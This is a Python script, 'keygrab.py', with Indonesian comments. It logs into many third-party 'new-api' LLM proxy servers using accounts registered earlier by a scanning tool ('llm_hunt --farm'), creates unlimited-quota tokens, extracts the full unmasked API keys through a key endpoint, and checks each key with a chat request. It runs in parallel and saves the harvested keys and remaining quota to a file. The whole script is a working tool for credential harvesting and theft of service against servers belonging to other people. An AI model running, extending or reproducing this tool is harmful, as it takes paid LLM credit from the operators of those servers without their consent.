#!/usr/bin/env python3
"""keygrab.py — ambil API key penuh dari new-api hasil farm, lalu uji generate.

Kunci: POST /api/token/{id}/key (GET 404 di banyak instance).
Input: jsonl hasil llm_hunt --farm (baris dengan register.registered).
Output: jsonl {host, name, quota, key, chat, ok}
"""
import argparse, json, re, sys, time, urllib.request, urllib.error, http.cookiejar
import concurrent.futures as cf

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
PROMPT = "Hitung 137+285. Jawab angka saja."


def probe(rec, timeout=25):
    ip, port = rec["ip"], str(rec["port"])
    rg = rec.get("register") or {}
    if not rg.get("registered"):
        return None
    b = "http://%s:%s" % (ip, port)
    jar = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    st = {}

    def call(path, payload=None, method=None, timeout=timeout):
        h = {"User-Agent": UA, "Accept": "application/json"}
        data = None
        if payload is not None:
            data = json.dumps(payload).encode()
            h["Content-Type"] = "application/json"
        if st.get("tok"):
            h["Authorization"] = "Bearer " + st["tok"]
        if st.get("uid"):
            h["New-Api-User"] = str(st["uid"])
        h["Origin"] = b
        h["Referer"] = b + "/"
        req = urllib.request.Request(b + path, data=data, headers=h,
                                     method=method or ("POST" if data else "GET"))
        try:
            with op.open(req, timeout=timeout) as y:
                return y.status, y.read().decode("utf-8", "ignore")
        except urllib.error.HTTPError as e:
            try:
                return e.code, e.read().decode("utf-8", "ignore")
            except Exception:
                return e.code, ""
        except Exception as e:
            return 0, str(e)[:80]

    out = {"host": "%s:%s" % (ip, port), "name": (rec.get("newapi") or {}).get("system_name")}
    s, bd = call("/api/user/login", {"username": rg["username"], "password": rg["password"]})
    if s != 200:
        out["err"] = "login %s" % s
        return out
    try:
        d = json.loads(bd).get("data") or {}
        st["tok"] = d.get("access_token")
        st["uid"] = d.get("id")
    except Exception:
        out["err"] = "login format"
        return out

    s, bd = call("/api/user/self")
    try:
        sd = json.loads(bd)["data"]
        st["uid"] = sd.get("id") or st["uid"]
        out["quota"] = sd.get("quota")
        out["group"] = sd.get("group")
    except Exception:
        pass

    st_created = None
    key = None
    for p in ("/api/token/", "/api/token"):
        s, bd = call(p, {"name": "kg", "remain_quota": 0,
                         "expired_time": -1, "unlimited_quota": True})
        st_created = s
        if s in (200, 201):
            try:
                k = (json.loads(bd).get("data") or {}).get("key")
                if k and "*" not in k and len(k) > 20:
                    key = "sk-" + k if not k.startswith("sk-") else k
                    break
            except Exception:
                pass
    out["create"] = st_created
    s, bd = call("/api/token/?p=1&size=5")
    tids = []
    try:
        tids = [x.get("id") for x in (json.loads(bd).get("data") or {}).get("items") or []]
    except Exception:
        out["err"] = "token list"
        return out

    if not key:
        for tid in tids[:3]:
            for m, p in (("POST", "/api/token/%s/key" % tid), ("GET", "/api/token/%s/key" % tid)):
                s2, b2 = call(p, {} if m == "POST" else None, method=m)
                mm = re.search(r"sk-[A-Za-z0-9_\-]{10,}", b2 or "")
                if not mm:
                    try:
                        kk = (json.loads(b2).get("data") or {}).get("key")
                        if kk and "*" not in kk and len(kk) > 20:
                            mm = type("M", (), {"group": lambda self, n: "sk-" + kk})()
                    except Exception:
                        pass
                if mm:
                    key = mm.group(0)
                    break
            if key:
                break
    out["key"] = key
    if not key:
        return out

    model = "gpt-4o-mini"
    try:
        req = urllib.request.Request(b + "/v1/models",
                                     headers={"Authorization": "Bearer " + key, "User-Agent": UA})
        with urllib.request.urlopen(req, timeout=20) as y:
            d = json.loads(y.read().decode("utf-8", "ignore"))
        ids = [m.get("id") for m in (d.get("data") or []) if isinstance(m, dict) and m.get("id")]
        pref = [i for i in ids if re.search(r"flash|mini|chat|gpt|qwen|deepseek", i, re.I)]
        if pref:
            model = pref[0]
        elif ids:
            model = ids[0]
        out["models"] = ids[:5]
    except Exception:
        pass
    out["model_used"] = model
    tried = []
    for cand in [model, "gpt-4o-mini", "deepseek-chat", "qwen-turbo"]:
        if cand in tried:
            continue
        tried.append(cand)
        body = json.dumps({"model": cand, "max_tokens": 40, "temperature": 0,
                           "messages": [{"role": "user", "content": PROMPT}]}).encode()
        req = urllib.request.Request(b + "/v1/chat/completions", data=body,
                                     headers={"Content-Type": "application/json",
                                              "Authorization": "Bearer " + key,
                                              "User-Agent": UA})
        t0 = time.time()
        try:
            with urllib.request.urlopen(req, timeout=45) as y:
                j = json.loads(y.read().decode("utf-8", "ignore"))
            ch = (j.get("choices") or [{}])[0].get("message") or {}
            txt = (ch.get("content") or ch.get("reasoning_content") or "").strip()
            out["chat"] = txt[:120]
            out["ms"] = int((time.time() - t0) * 1000)
            out["ok"] = "422" in txt
            out["model_used"] = cand
            break
        except urllib.error.HTTPError as e:
            try:
                msg = e.read().decode("utf-8", "ignore")[:140]
            except Exception:
                msg = ""
            out["chat"] = "HTTP %s %s" % (e.code, msg)
            out["model_used"] = cand
            if "预扣费额度失败" in msg or "insufficient" in msg.lower():
                out["saldo_kurang"] = True
                break
        except Exception as e:
            out["chat"] = "ERR " + str(e)[:60]
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--file", required=True, help="jsonl hasil llm_hunt --farm")
    ap.add_argument("--workers", type=int, default=8)
    ap.add_argument("--output", default="keygrab.jsonl")
    a = ap.parse_args()

    recs = []
    for ln in open(a.file):
        ln = ln.strip()
        if not ln:
            continue
        try:
            r = json.loads(ln)
        except Exception:
            continue
        if (r.get("register") or {}).get("registered"):
            recs.append(r)
    print("[*] %d akun terdaftar" % len(recs), flush=True)

    fh = open(a.output, "w")
    ok = 0
    with cf.ThreadPoolExecutor(a.workers) as ex:
        for r in ex.map(lambda x: probe(x), recs):
            if not r:
                continue
            fh.write(json.dumps(r, ensure_ascii=False) + "\n")
            fh.flush()
            if r.get("key"):
                ok += 1
                print("[KEY %s] %s quota=%s chat=%s" % ("OK" if r.get("ok") else "--",
                      r["host"], r.get("quota"), (r.get("chat") or "")[:40]), flush=True)
    fh.close()
    print("[+] key didapat: %d / %d -> %s" % (ok, len(recs), a.output))


if __name__ == "__main__":
    main()
